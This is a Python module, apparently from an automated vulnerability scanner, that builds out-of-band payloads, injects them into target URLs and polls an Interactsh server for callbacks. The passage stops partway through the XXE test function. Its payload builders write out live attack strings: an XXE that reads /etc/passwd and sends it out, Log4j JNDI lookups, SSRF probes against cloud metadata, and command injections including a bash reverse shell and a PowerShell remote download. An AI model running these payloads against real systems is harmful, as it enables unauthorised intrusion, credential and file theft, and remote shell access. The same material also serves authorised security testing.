"""
OOB ENGINE — Out-of-Band Interaction Engine
============================================
Private interactsh-server integration for blind vulnerability detection.

Infrastructure is configured through environment variables and is never embedded in source.

Usage:
    from engines.oob_engine import oob_engine

    # Generate unique payload
    payload = oob_engine.generate_payload("ssrf")  # "ssrf-a3f8c2.whoopbhapzham.my.id"

    # Inject ke target, tunggu callback
    result = oob_engine.test_and_poll("ssrf", poll_func=lambda: requests.get(target_url))
"""

import base64
import json
import os
import random
import re
import string
import time
import threading
import uuid
from dataclasses import asdict, dataclass
from datetime import datetime, timezone
from core.tool_transport import guarded_requests as requests
from typing import Optional, Dict, Any, Callable, List, Literal, Iterable
from urllib.parse import quote, urlencode

from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding, rsa
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from core.oob_correlation import OobCorrelationResult, correlate_interactions


# ============================================================
# OOB CONFIGURATION
# ============================================================
OOB_DOMAIN = os.environ.get("OOB_DOMAIN", "")
OOB_SERVER_IP = os.environ.get("OOB_SERVER_IP", "")
OOB_AUTH_TOKEN = os.environ.get("OOB_AUTH_TOKEN", "")
# Native Interactsh endpoint. The old OOB_LOGS_ENDPOINT was an Azure-only
# adapter and is intentionally not used for self-hosted Interactsh.
OOB_SERVER_URL = os.environ.get("OOB_SERVER_URL", "")
OOB_LOGS_ENDPOINT = os.environ.get("OOB_LOGS_ENDPOINT", "")
OOB_POLL_TIMEOUT = 10  # seconds
OOB_POLL_INTERVAL = 2  # seconds between polls


OOB_DEFAULT_BUDGETS = {
    "ssrf": 8,
    "xxe": 4,
    "log4j": 5,
    "rce": 6,
}

OobLedgerStatus = Literal["correlated", "missing", "stale", "ambiguous"]
OobControlStatus = Literal["not_checked", "clean", "contaminated", "inconclusive"]
OobReproductionStatus = Literal["not_checked", "fresh", "reused", "inconclusive"]


@dataclass(frozen=True)
class OobLedgerV1:
    """Redacted, typed ledger for one OOB injection/poll decision.

    The ledger intentionally stores digests and counts rather than raw
    callback requests.  A correlated callback is still only an observation;
    promotion to a validated finding remains the responsibility of the proof
    and validation layers.
    """

    schema_version: Literal["1.0"] = "1.0"
    correlation_id: str = ""
    callback_domain: str = ""
    vuln_type: str = ""
    issued_at: Optional[str] = None
    poll_duration: float = 0.0
    status: OobLedgerStatus = "missing"
    matched_count: int = 0
    target_attributed: bool = False
    stale_callback: bool = False
    interaction_digests: tuple[str, ...] = ()
    injection_attempts: int = 0
    protocols_seen: tuple[str, ...] = ()
    control_correlation_id: str = ""
    control_status: OobControlStatus = "not_checked"
    control_without_callback: bool = False
    reproduction_correlation_id: str = ""
    reproduction_status: OobReproductionStatus = "not_checked"
    reproduction_target_attributed: bool = False
    reproduction_stale_callback: bool = False

    def to_dict(self) -> Dict[str, Any]:
        result = asdict(self)
        result["interaction_digests"] = list(self.interaction_digests)
        result["protocols_seen"] = list(self.protocols_seen)
        return result

    def model_dump(self, *, mode: str = "json") -> Dict[str, Any]:
        return self.to_dict()


_CORRELATION_TOKEN_CHARS = r"A-Za-z0-9_-"


def _contains_exact_correlation(value: Any, correlation_id: str) -> bool:
    """Match a correlation ID as a complete token, never as a substring."""

    token = str(correlation_id or "").strip()
    if not token:
        return False
    pattern = re.compile(
        rf"(?<![{_CORRELATION_TOKEN_CHARS}]){re.escape(token)}"
        rf"(?![{_CORRELATION_TOKEN_CHARS}])",
        flags=re.IGNORECASE,
    )
    return bool(pattern.search(str(value or "")))


def _string_values(value: Any) -> Iterable[str]:
    if isinstance(value, dict):
        for item in value.values():
            yield from _string_values(item)
    elif isinstance(value, (list, tuple, set, frozenset)):
        for item in value:
            yield from _string_values(item)
    elif isinstance(value, str):
        yield value


def _random_id(length: int = 6) -> str:
    """Generate random alphanumeric ID."""
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=length))


def _domain_of(url: str) -> str:
    from urllib.parse import urlparse
    try:
        return urlparse(url).netloc.split(":")[0].lower()
    except Exception:
        return url


def _logger():
    try:
        from custom_tools import exec_logger
        return exec_logger
    except Exception:
        return None


class _InteractshClient:
    """Small native Interactsh client used by the OOB engine.

    Interactsh does not expose a generic ``/logs`` endpoint. Clients register
    an RSA key/session at ``/register`` and retrieve encrypted interactions
    from ``/poll``. Keeping this protocol here lets the existing payload
    builders and correlation matching remain unchanged.
    """

    def __init__(self, server_url: str, token: str):
        self.server_url = server_url.rstrip("/")
        self.token = token
        self.private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        self.correlation_id = base64.b32encode(os.urandom(12)).decode("ascii").lower().rstrip("=")[:20]
        self.secret_key = str(uuid.uuid4())
        self._register()

    @staticmethod
    def _encoded_public_key(public_key) -> str:
        der = public_key.public_bytes(
            serialization.Encoding.DER,
            serialization.PublicFormat.SubjectPublicKeyInfo,
        )
        pem_body = base64.encodebytes(der)
        pem = b"-----BEGIN RSA PUBLIC KEY-----\n" + pem_body + b"-----END RSA PUBLIC KEY-----\n"
        return base64.b64encode(pem).decode("ascii")

    def _headers(self) -> Dict[str, str]:
        headers = {"Accept": "application/json", "Content-Type": "application/json"}
        if self.token:
            headers["Authorization"] = self.token
        return headers

    def _register(self) -> None:
        payload = {
            "public-key": self._encoded_public_key(self.private_key.public_key()),
            "secret-key": self.secret_key,
            "correlation-id": self.correlation_id,
        }
        response = requests.post(
            f"{self.server_url}/register",
            json=payload,
            headers=self._headers(),
            timeout=10,
            verify=False,
            # Registration is an operator-owned OOB control-plane action. It
            # remains constrained by the exact `oob` provider allowlist.
            approved=True,
            provider_id="oob",
        )
        if response.status_code == 401:
            raise RuntimeError("Interactsh authentication failed — check OOB_AUTH_TOKEN")
        if response.status_code != 200:
            raise RuntimeError(
                f"Interactsh registration failed ({response.status_code}): {response.text[:200]}"
            )
        try:
            data = response.json()
        except ValueError as exc:
            raise RuntimeError("Interactsh registration returned invalid JSON") from exc
        if data.get("message") != "registration successful":
            raise RuntimeError("Interactsh registration was not accepted")

    def _decrypt(self, aes_key: str, encrypted: str) -> bytes:
        wrapped_key = base64.b64decode(aes_key)
        key = self.private_key.decrypt(
            wrapped_key,
            padding.OAEP(
                mgf=padding.MGF1(algorithm=hashes.SHA256()),
                algorithm=hashes.SHA256(),
                label=None,
            ),
        )
        ciphertext = base64.b64decode(encrypted)
        if len(ciphertext) < 16:
            raise ValueError("Interactsh ciphertext is shorter than its IV")
        decryptor = Cipher(
            algorithms.AES(key),
            modes.CTR(ciphertext[:16]),
        ).decryptor()
        return decryptor.update(ciphertext[16:]) + decryptor.finalize()

    def poll(self) -> List[Dict[str, Any]]:
        query = urlencode({"id": self.correlation_id, "secret": self.secret_key})
        response = requests.get(
            f"{self.server_url}/poll?{query}",
            headers=self._headers(),
            timeout=10,
            verify=False,
            provider_id="oob",
        )
        if response.status_code == 401:
            raise RuntimeError("Interactsh authentication failed — check OOB_AUTH_TOKEN")
        if response.status_code != 200:
            raise RuntimeError(
                f"Interactsh poll failed ({response.status_code}): {response.text[:200]}"
            )

        payload = response.json()
        interactions: List[Dict[str, Any]] = []
        for encrypted in (payload.get("data") or []):
            try:
                decoded = json.loads(self._decrypt(payload.get("aes_key", ""), encrypted))
            except (ValueError, TypeError, json.JSONDecodeError):
                continue
            if isinstance(decoded, dict):
                interactions.append(decoded)

        for plaintext in (payload.get("extra") or []) + (payload.get("tlddata") or []):
            try:
                decoded = json.loads(plaintext)
            except (TypeError, json.JSONDecodeError):
                continue
            if isinstance(decoded, dict):
                interactions.append(decoded)
        return interactions


# ============================================================
# OOB ENGINE CLASS
# ============================================================
class OOBEngine:
    """
    Out-of-Band interaction engine.
    Handles payload generation, polling, and result mapping.
    """

    def __init__(self):
        if not OOB_DOMAIN:
            raise RuntimeError("OOB_DOMAIN must be configured")
        self.domain = OOB_DOMAIN
        self.server_ip = OOB_SERVER_IP
        self.auth_token = OOB_AUTH_TOKEN
        self.server_url = (OOB_SERVER_URL or f"http://{self.domain}").rstrip("/")
        self.logs_endpoint = OOB_LOGS_ENDPOINT  # retained for config compatibility
        self._interactsh_client: Optional[_InteractshClient] = None
        self._interaction_cache: List[Dict[str, Any]] = []
        self._lock = threading.Lock()

    # ── Payload Generation ────────────────────────────────────────────────────

    def generate_correlation_id(self, vuln_type: str) -> str:
        """
        Generate unique correlation ID for tracking.
        Format: {vuln_type}-{random6}
        Contoh: ssrf-a3f8c2, xxe-b7d1e4, rce-k9m2n5
        """
        return f"{vuln_type}-{_random_id(6)}"

    def _ensure_interactsh_session(self) -> None:
        """Register the polling session before an OOB request is injected."""
        with self._lock:
            if self._interactsh_client is None:
                self._interactsh_client = _InteractshClient(self.server_url, self.auth_token)

    def generate_subdomain(self, vuln_type: str) -> str:
        """
        Generate full subdomain payload.
        Contoh: ssrf-a3f8c2.whoopbhapzham.my.id
        """
        return f"{self.generate_correlation_id(vuln_type)}.{self.domain}"

    def generate_url(self, vuln_type: str, path: str = "") -> str:
        """
        Generate full callback URL.
        Contoh: http://ssrf-a3f8c2.whoopbhapzham.my.id/path
        """
        subdomain = self.generate_subdomain(vuln_type)
        if path:
            path = path.lstrip("/")
            return f"http://{subdomain}/{path}"
        return f"http://{subdomain}"

    # ── Specific Payload Builders ─────────────────────────────────────────────

    def build_ssrf_payload(self, param: str = "url") -> Dict[str, str]:
        """
        Build SSRF payload.
        Returns dict with correlation_id, payload_url, dan beberapa format.
        """
        cid = self.generate_correlation_id("ssrf")
        subdomain = f"{cid}.{self.domain}"
        callback_url = f"http://{subdomain}"

        return {
            "correlation_id": cid,
            "subdomain": subdomain,
            "callback_url": callback_url,
            "payloads": {
                "url_param": callback_url,
                "ip_decimal": str(int.from_bytes(bytes([127, 0, 0, 1]), "big")),
                "ip_hex": "0x7f000001",
                "url_encoded": quote(callback_url),
                "dns_rebind": f"http://127.0.0.1.{subdomain}",
                "aws_metadata": "http://169.254.169.254/latest/meta-data/",
                "gcp_metadata": "http://metadata.google.internal/computeMetadata/v1/",
                "file_read": "file:///etc/passwd",
            },
            "header_payloads": {
                "X-Forwarded-Host": subdomain,
                "X-Forwarded-For": f"127.0.0.1, {subdomain}",
                "X-Original-URL": f"/{subdomain}",
                "X-Rewrite-URL": f"/{subdomain}",
                "Referer": callback_url,
                "Origin": callback_url,
            },
        }

    def build_xxe_payload(self, param: str = "data") -> Dict[str, Any]:
        """
        Build Blind XXE payload with external DTD callback.
        Returns dict with correlation_id, XML payloads, dan DTD content.
        """
        cid = self.generate_correlation_id("xxe")
        subdomain = f"{cid}.{self.domain}"
        dtd_url = f"http://{subdomain}/malicious.dtd"

        # Standard blind XXE — fetch file via external DTD
        xss_payload = f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://{subdomain}/?data=%file;'>">
  %eval;
  %exfil;
]>
<root>&xxe;</root>"""

        # Simpler direct entity
        xxe_simple = f"""<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://{subdomain}/xxe-test">
]>
<root><data>&xxe;</data></root>"""

        # SSRF via XXE
        xxe_ssrf = f"""<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root><data>&xxe;</data></root>"""

        # SVG-based XXE
        xxe_svg = f"""<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "http://{subdomain}/svg-xxe">
]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg">
  <text font-size="16" x="0" y="16">&xxe;</text>
</svg>"""

        # External DTD content (hosted or injected)
        dtd_content = f"""<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://{subdomain}/?data=%file;'>">
%eval;
%exfil;"""

        return {
            "correlation_id": cid,
            "subdomain": subdomain,
            "dtd_url": dtd_url,
            "dtd_content": dtd_content,
            "payloads": {
                "blind_xxe": xss_payload,
                "simple_entity": xxe_simple,
                "ssrf_via_xxe": xxe_ssrf,
                "svg_upload": xxe_svg,
            },
            "content_types": [
                "application/xml",
                "text/xml",
                "application/soap+xml",
                "image/svg+xml",
            ],
        }

    def build_log4j_payload(self, param: str = "") -> Dict[str, str]:
        """
        Build Log4j (LogShell) JNDI injection payload.
        """
        cid = self.generate_correlation_id("log4j")
        subdomain = f"{cid}.{self.domain}"

        payloads = {
            "jndi_ldap": f"${{jndi:ldap://{subdomain}/a}}",
            "jndi_rmi": f"${{jndi:rmi://{subdomain}/a}}",
            "jndi_dns": f"${{jndi:dns://{subdomain}/a}}",
            "jndi_ldaps": f"${{jndi:ldaps://{subdomain}/a}}",
            "lowercase": f"${{jndi:ldap://{subdomain}/a}}",
            "upper_lower": f"${{jNdI:lDaP://{subdomain}/a}}",
            "env_lookup": f"${{jndi:ldap://{subdomain}/${{env:PATH}}}}",
            "nested": f"${{${{lower:j}}${{lower:n}}${{lower:d}}${{lower:i}}:ldap://{subdomain}/a}}",
        }

        # Header injection vectors (User-Agent, X-Api-Version, dll)
        header_vectors = {
            "User-Agent": payloads["jndi_ldap"],
            "X-Api-Version": payloads["jndi_ldap"],
            "X-Forwarded-For": f"127.0.0.1, {payloads['jndi_ldap']}",
            "Referer": f"https://example.com/{payloads['jndi_ldap']}",
            "Accept-Language": payloads["jndi_ldap"],
        }

        return {
            "correlation_id": cid,
            "subdomain": subdomain,
            "payloads": payloads,
            "header_vectors": header_vectors,
        }

    def build_rce_oob_payload(self, param: str = "cmd") -> Dict[str, str]:
        """
        Build Out-of-Band OS Command Injection payloads.
        """
        cid = self.generate_correlation_id("rce")
        subdomain = f"{cid}.{self.domain}"
        callback_url = f"http://{subdomain}"

        payloads = {
            "curl": f"curl {callback_url}",
            "wget": f"wget {callback_url}",
            "curl_silent": f"curl -s {callback_url}",
            "wget_quiet": f"wget -q -O- {callback_url}",
            "ping": f"ping -c 1 {subdomain}",
            "nslookup": f"nslookup {subdomain}",
            "dig": f"dig {subdomain}",
            "bash_tcp": f"bash -c 'exec bash -i &>/dev/tcp/{self.server_ip}/4444 <&1'",
            "python_http": f"python3 -c 'import urllib.request; urllib.request.urlopen(\"{callback_url}\")'",
            "perl_http": f"perl -e 'use LWP::Simple; get(\"{callback_url}\")'",
            "ruby_http": f"ruby -e 'require \"net/http\"; Net::HTTP.get(URI(\"{callback_url}\"))'",
            "windows_curl": f"curl.exe {callback_url}",
            "powershell": f"powershell -c \"(New-Object Net.WebClient).DownloadString('{callback_url}')\"",
        }

        return {
            "correlation_id": cid,
            "subdomain": subdomain,
            "callback_url": callback_url,
            "payloads": payloads,
        }

    def build_smuggling_oob_payload(self) -> Dict[str, str]:
        """
        Build HTTP Request Smuggling payload with OOB callback.
        """
        cid = self.generate_correlation_id("smuggle")
        subdomain = f"{cid}.{self.domain}"

        return {
            "correlation_id": cid,
            "subdomain": subdomain,
            "callback_url": f"http://{subdomain}",
        }

    def build_ssti_oob_payload(self) -> Dict[str, str]:
        """
        Build SSTI payload with OOB callback.
        """
        cid = self.generate_correlation_id("ssti")
        subdomain = f"{cid}.{self.domain}"
        callback_url = f"http://{subdomain}"

        payloads = {
            "jinja2_url": f"{{{{ ''.__class__.__mro__[1].__subclasses__() }}}}",
            "generic_curl": f"{{{{ ''.__class__.__mro__[1].__subclasses__() }}}}",
            "callback": callback_url,
        }

        return {
            "correlation_id": cid,
            "subdomain": subdomain,
            "callback_url": callback_url,
            "payloads": payloads,
        }

    def build_cors_oob_payload(self) -> Dict[str, str]:
        """
        Build CORS misconfig test payload with OOB origin.
        """
        cid = self.generate_correlation_id("cors")
        subdomain = f"{cid}.{self.domain}"

        return {
            "correlation_id": cid,
            "origin": f"http://{subdomain}",
            "subdomain": subdomain,
        }

    # ── Policy and ledger helpers ────────────────────────────────────────────

    def budget_for(self, vuln_type: str, attack_policy: Any = None) -> int:
        """Return the bounded OOB attempt budget for a vulnerability family.

        The family ceiling is part of the 2C OOB policy.  When an
        ``AttackPolicyV1`` is supplied, its tighter policy budget wins.  A
        missing or invalid policy never widens the OOB ceiling and invalid
        policy input fails closed with a zero budget.
        """

        family = str(vuln_type or "").strip().lower().replace("-", "_")
        aliases = {
            "blind_ssrf": "ssrf",
            "oob_ssrf": "ssrf",
            "blind_xxe": "xxe",
            "log_shell": "log4j",
            "log4shell": "log4j",
            "oob_rce": "rce",
        }
        family = aliases.get(family, family)
        ceiling = int(OOB_DEFAULT_BUDGETS.get(family, 0))
        if ceiling <= 0:
            return 0
        if attack_policy is None:
            return ceiling

        try:
            from core.attack_policy import budget_for as attack_budget_for

            policy_budget = int(attack_budget_for(attack_policy, f"{family}_oob"))
        except Exception:
            return 0
        if policy_budget <= 0:
            return 0
        return min(ceiling, policy_budget)

    @staticmethod
    def _protocols_seen(interactions: Iterable[Dict[str, Any]]) -> tuple[str, ...]:
        protocols = {
            str(item.get("protocol") or "unknown").strip().lower()
            for item in interactions or ()
            if isinstance(item, dict)
        }
        return tuple(sorted(item for item in protocols if item))

    def _build_oob_ledger(
        self,
        correlation_id: str,
        *,
        vuln_type: str,
        issued_at: Optional[datetime],
        poll_duration: float,
        correlation: Optional[OobCorrelationResult],
        interactions: Iterable[Dict[str, Any]],
        injection_attempts: int,
        control_correlation_id: str = "",
        control_status: OobControlStatus = "not_checked",
        control_without_callback: bool = False,
        reproduction_correlation_id: str = "",
        reproduction_status: OobReproductionStatus = "not_checked",
        reproduction_target_attributed: bool = False,
        reproduction_stale_callback: bool = False,
    ) -> Dict[str, Any]:
        status = correlation.status if correlation else "missing"
        if status not in {"correlated", "missing", "stale", "ambiguous"}:
            status = "missing"
        issued = issued_at.astimezone(timezone.utc).isoformat() if issued_at else None
        ledger = OobLedgerV1(
            correlation_id=str(correlation_id or ""),
            callback_domain=f"{correlation_id}.{self.domain}",
            vuln_type=str(vuln_type or "unknown"),
            issued_at=issued,
            poll_duration=round(max(0.0, float(poll_duration)), 2),
            status=status,
            matched_count=int(correlation.matched_count) if correlation else 0,
            target_attributed=bool(correlation and correlation.target_attributed),
            stale_callback=bool(correlation and correlation.stale_callback),
            interaction_digests=(
                tuple(correlation.interaction_digests)
                if correlation
                else ()
            ),
            injection_attempts=max(0, int(injection_attempts)),
            protocols_seen=self._protocols_seen(interactions),
            control_correlation_id=str(control_correlation_id or ""),
            control_status=control_status if control_status in {"not_checked", "clean", "contaminated", "inconclusive"} else "inconclusive",
            control_without_callback=bool(control_without_callback),
            reproduction_correlation_id=str(reproduction_correlation_id or ""),
            reproduction_status=reproduction_status if reproduction_status in {"not_checked", "fresh", "reused", "inconclusive"} else "inconclusive",
            reproduction_target_attributed=bool(reproduction_target_attributed),
            reproduction_stale_callback=bool(reproduction_stale_callback),
        )
        return ledger.to_dict()

    # ── Polling ───────────────────────────────────────────────────────────────

    def poll_logs(
        self,
        correlation_id: str,
        timeout: int = OOB_POLL_TIMEOUT,
        interval: float = OOB_POLL_INTERVAL,
        issued_at: Optional[datetime] = None,
        vuln_type: str = "",
        injection_attempts: int = 0,
    ) -> Dict[str, Any]:
        """
        Poll interactsh server logs for cek apakah ada interaction
        with correlation_id that dicari.

        Returns:
            {
                "status": "vulnerable" | "secure" | "error",
                "found": bool,
                "interactions": [...],
                "poll_duration": float,
                "poc_details": {...}
            }
        """
        start_time = time.monotonic()
        issued_at = issued_at or datetime.now(timezone.utc)
        last_error = None
        last_correlation = None
        last_matches: List[Dict[str, Any]] = []

        while (time.monotonic() - start_time) < timeout:
            try:
                with self._lock:
                    if self._interactsh_client is None:
                        self._interactsh_client = _InteractshClient(self.server_url, self.auth_token)
                    self._interaction_cache.extend(self._interactsh_client.poll())
                    self._interaction_cache = self._interaction_cache[-2000:]
                    matches = self._find_matches(correlation_id, self._interaction_cache)
                    last_matches = matches
                    correlation = correlate_interactions(
                        correlation_id,
                        matches,
                        expected_domain=f"{correlation_id}.{self.domain}",
                        issued_at=issued_at,
                    )
                    last_correlation = correlation

                if correlation.status == "correlated":
                    elapsed = time.monotonic() - start_time
                    return {
                        "status": "vulnerable",
                        "found": True,
                        "interactions": matches,
                        "interaction_count": correlation.matched_count,
                        "correlation_status": correlation.status,
                        "target_attributed": correlation.target_attributed,
                        "stale_callback": correlation.stale_callback,
                        "poll_duration": round(elapsed, 2),
                        "oob_ledger": self._build_oob_ledger(
                            correlation_id,
                            vuln_type=vuln_type or str(correlation_id).split("-", 1)[0],
                            issued_at=issued_at,
                            poll_duration=elapsed,
                            correlation=correlation,
                            interactions=matches,
                            injection_attempts=injection_attempts,
                        ),
                        "poc_details": {
                            "correlation_id": correlation_id,
                            "callback_domain": f"{correlation_id}.{self.domain}",
                            "server": f"{self.server_ip}",
                            "first_interaction": matches[0] if matches else None,
                            "protocols_seen": list(set(m.get("protocol", "unknown") for m in matches)),
                            "interaction_digests": correlation.interaction_digests,
                        },
                    }

            except requests.exceptions.Timeout:
                last_error = "Poll request timeout"
            except requests.exceptions.ConnectionError:
                last_error = "Cannot connect to OOB server"
            except Exception as e:
                last_error = str(e)

            time.sleep(interval)

        # Timeout reached — no interaction found
        elapsed = time.monotonic() - start_time
        inconclusive = bool(last_correlation and last_correlation.status in {"stale", "ambiguous"})
        ledger = self._build_oob_ledger(
            correlation_id,
            vuln_type=vuln_type or str(correlation_id).split("-", 1)[0],
            issued_at=issued_at,
            poll_duration=elapsed,
            correlation=last_correlation,
            interactions=last_matches,
            injection_attempts=injection_attempts,
        )
        return {
            "status": "inconclusive" if inconclusive else "secure",
            "found": False,
            "interactions": [],
            "poll_duration": round(elapsed, 2),
            "error": last_error,
            "correlation_status": last_correlation.status if last_correlation else "missing",
            "target_attributed": False,
            "stale_callback": bool(last_correlation and last_correlation.stale_callback),
            "oob_ledger": ledger,
            "poc_details": {},
        }

    def _find_matches(self, correlation_id: str, interactions: list) -> list:
        """
        Cari correlation_id sebagai exact token di dalam interactions.

        Support DNS, HTTP, LDAP, SMTP, dan adapter fields lain tanpa
        substring matching.  Misalnya ``ssrf-ab12`` tidak boleh match
        ``ssrf-ab123`` atau ``prefix-ssrf-ab12-suffix``.
        """
        matches = []

        for interaction in interactions:
            if not isinstance(interaction, dict):
                continue
            if any(
                _contains_exact_correlation(value, correlation_id)
                for value in _string_values(interaction)
            ):
                matches.append(interaction)

        return matches

    # ── High-Level Test Functions ─────────────────────────────────────────────

    def test_blind_ssrf(
        self,
        url: str,
        params: str = "",
        headers_json: str = "",
        exec_logger=None,
        attack_policy: Any = None,
        insertion_points: Any = None,
    ) -> Dict[str, Any]:
        """
        Full blind SSRF test with a typed differential OOB proof envelope.

        The primary run, a no-injection control, and (when a primary callback
        is observed) a fresh reproduction use different correlation IDs.  A
        callback is therefore only a candidate signal until the control is
        clean and the reproduction is fresh; the deterministic validator still
        owns the final promotion decision.

        ``insertion_points`` (from ``core.insertion_points``) optionally
        replaces the default query/header/cookie candidate list with the
        deterministic cartesian enumerator. Each point carries
        ``location``/``name``; the shared family budget still caps attempts.
        """
        from core.rate_limiter import rate_limiter
        try:
            from core.oob_policy import resolve_points as _resolve_oob_points
        except Exception:
            _resolve_oob_points = None
        domain = _domain_of(url)

        self._ensure_interactsh_session()
        ssrf_payload = self.build_ssrf_payload()
        cid = ssrf_payload["correlation_id"]
        callback_url = ssrf_payload["callback_url"]
        issued_at = datetime.now(timezone.utc)

        if exec_logger:
            exec_logger.add_log("OOB Blind SSRF", "START",
                f"Testing blind SSRF on {url} | callback: {callback_url}")

        param_list = [p.strip() for p in params.split(",")] if params else [
            "url", "uri", "link", "src", "source", "href",
            "path", "dest", "destination", "redirect", "proxy",
            "fetch", "load", "file", "image", "callback",
            "webhook", "endpoint", "api", "service",
        ]

        custom_headers = {}
        if headers_json:
            try:
                custom_headers = json.loads(headers_json)
            except Exception:
                pass

        header_items = list(ssrf_payload["header_payloads"].items())
        cookie_items = [(param, callback_url) for param in param_list]
        candidates = []
        for index in range(max(len(param_list), len(header_items), len(cookie_items))):
            if index < len(param_list):
                candidates.append(("query", param_list[index], callback_url))
            if index < len(header_items):
                header_name, header_value = header_items[index]
                candidates.append(("header", header_name, header_value))
            if index < len(cookie_items):
                cookie_name, cookie_value = cookie_items[index]
                candidates.append(("cookie", cookie_name, cookie_value))

        budget = self.budget_for("ssrf", attack_policy)

        if insertion_points and _resolve_oob_points is not None:
            resolved = _resolve_oob_points(insertion_points, param_list, budget)
            candidates = []
            for point in resolved:
                if isinstance(point, dict):
                    location = str(point.get("location") or "query")
                    name = str(point.get("name") or "")
                else:
                    location, name = "query", str(point)
                if not name:
                    continue
                if location == "header":
                    header_value = dict(header_items).get(name, callback_url)
                    candidates.append(("header", name, header_value))
                elif location == "cookie":
                    candidates.append(("cookie", name, callback_url))
                else:
                    candidates.append(("query", name, callback_url))

        def inject(probe_payload: Dict[str, Any], probe_budget: int) -> List[Dict[str, Any]]:
            """Dispatch one bounded probe set and keep only redacted metadata."""
            probe_callback = str(probe_payload.get("callback_url") or "")
            probe_candidates = []
            for index in range(max(len(param_list), len(probe_payload.get("header_payloads") or {}), len(cookie_items))):
                if index < len(param_list):
                    probe_candidates.append(("query", param_list[index], probe_callback))
                header_values = list((probe_payload.get("header_payloads") or {}).items())
                if index < len(header_values):
                    header_name, header_value = header_values[index]
                    probe_candidates.append(("header", header_name, header_value))
                if index < len(cookie_items):
                    cookie_name, _ = cookie_items[index]
                    probe_candidates.append(("cookie", cookie_name, probe_callback))

            details: List[Dict[str, Any]] = []
            for location, name, value in probe_candidates[:max(0, probe_budget)]:
                try:
                    rate_limiter.wait(domain)
                    if location == "query":
                        test_url = f"{url}{'&' if '?' in url else '?'}{name}={quote(value)}"
                        resp = requests.get(test_url, timeout=8, verify=False, allow_redirects=False)
                        method = "GET"
                    elif location == "header":
                        resp = requests.get(
                            url,
                            headers={**custom_headers, name: value},
                            timeout=8,
                            verify=False,
                            allow_redirects=False,
                        )
                        method = "HEADER"
                    else:
                        resp = requests.get(
                            url,
                            headers=custom_headers,
                            cookies={name: value},
                            timeout=8,
                            verify=False,
                            allow_redirects=False,
                        )
                        method = "COOKIE"
                    details.append({"location": location, "name": name, "status": resp.status_code, "method": method})
                except Exception as exc:
                    details.append({"location": location, "name": name, "error": type(exc).__name__})
            return details

        # One shared budget covers query, header, and cookie branches for the
        # primary injection run.  The clean control deliberately sends no
        # request containing its callback domain.
        inject_details = inject(ssrf_payload, budget)

        # Poll for OOB interaction
        if exec_logger:
            exec_logger.add_log("OOB Blind SSRF", "PROCESSING",
                f"Polling OOB server for correlation_id: {cid}")

        poll_result = self.poll_logs(
            cid,
            issued_at=issued_at,
            vuln_type="ssrf",
            injection_attempts=len(inject_details),
        )

        control_payload = self.build_ssrf_payload()
        control_cid = control_payload["correlation_id"]
        control_issued_at = datetime.now(timezone.utc)
        control_poll = self.poll_logs(
            control_cid,
            issued_at=control_issued_at,
            vuln_type="ssrf",
            injection_attempts=0,
        )
        if control_poll.get("found"):
            control_status: OobControlStatus = "contaminated"
        elif control_poll.get("status") == "secure" and control_poll.get("correlation_status") == "missing":
            control_status = "clean"
        else:
            control_status = "inconclusive"

        reproduction_payload: Dict[str, Any] = {}
        reproduction_poll: Dict[str, Any] = {}
        reproduction_cid = ""
        reproduction_status: OobReproductionStatus = "not_checked"
        reproduction_details: List[Dict[str, Any]] = []
        if poll_result.get("found"):
            reproduction_payload = self.build_ssrf_payload()
            reproduction_cid = reproduction_payload["correlation_id"]
            reproduction_issued_at = datetime.now(timezone.utc)
            reproduction_details = inject(reproduction_payload, budget)
            reproduction_poll = self.poll_logs(
                reproduction_cid,
                issued_at=reproduction_issued_at,
                vuln_type="ssrf",
                injection_attempts=len(reproduction_details),
            )
            if reproduction_poll.get("found") and reproduction_poll.get("correlation_status") == "correlated":
                reproduction_status = "fresh"
            elif reproduction_poll.get("correlation_status") in {"stale", "ambiguous"}:
                reproduction_status = "inconclusive"
            else:
                reproduction_status = "inconclusive"

        primary_ledger = dict(poll_result.get("oob_ledger") or {})
        primary_ledger.update({
            "control_correlation_id": control_cid,
            "control_status": control_status,
            "control_without_callback": control_status == "clean",
            "reproduction_correlation_id": reproduction_cid,
            "reproduction_status": reproduction_status,
            "reproduction_target_attributed": bool(reproduction_poll.get("target_attributed")),
            "reproduction_stale_callback": bool(reproduction_poll.get("stale_callback")),
        })

        result = {
            "status": (
                "vulnerable"
                if poll_result.get("found")
                else poll_result["status"]
            ),
            "found": poll_result["found"],
            "correlation_id": cid,
            "callback_url": callback_url,
            "injection_attempts": len(inject_details),
            "injection_details": inject_details,
            "poll_duration": poll_result["poll_duration"],
            "interactions": poll_result.get("interactions", []),
            "oob_ledger": primary_ledger,
            "poc_details": poll_result.get("poc_details", {}),
            "correlation_status": poll_result.get("correlation_status", "missing"),
            "target_attributed": bool(poll_result.get("target_attributed")),
            "stale_callback": bool(poll_result.get("stale_callback")),
            "control_correlation_id": control_cid,
            "control_status": control_status,
            "control_without_callback": control_status == "clean",
            "reproduction_correlation_id": reproduction_cid,
            "reproduction_status": reproduction_status,
            "reproduction_target_attributed": bool(reproduction_poll.get("target_attributed")),
            "reproduction_stale_callback": bool(reproduction_poll.get("stale_callback")),
            "reproduction_injection_attempts": len(reproduction_details),
            "reproduction_injection_details": reproduction_details,
        }

        if exec_logger:
            status_log = "WARNING" if poll_result["found"] else "SUCCESS"
            exec_logger.add_log("OOB Blind SSRF", status_log,
                f"Result: {poll_result['status']} | Interactions: {poll_result.get('interaction_count', 0)}")

        return result

    def test_blind_xxe(
        self,
        url: str,
        content_type: str = "application/xml",
        exec_logger=None,
        attack_policy: Any = None,
    ) -> Dict[str, Any]:
        """
        Full blind XXE test:
        1. Generate OOB XXE payload
        2. Inject ke target
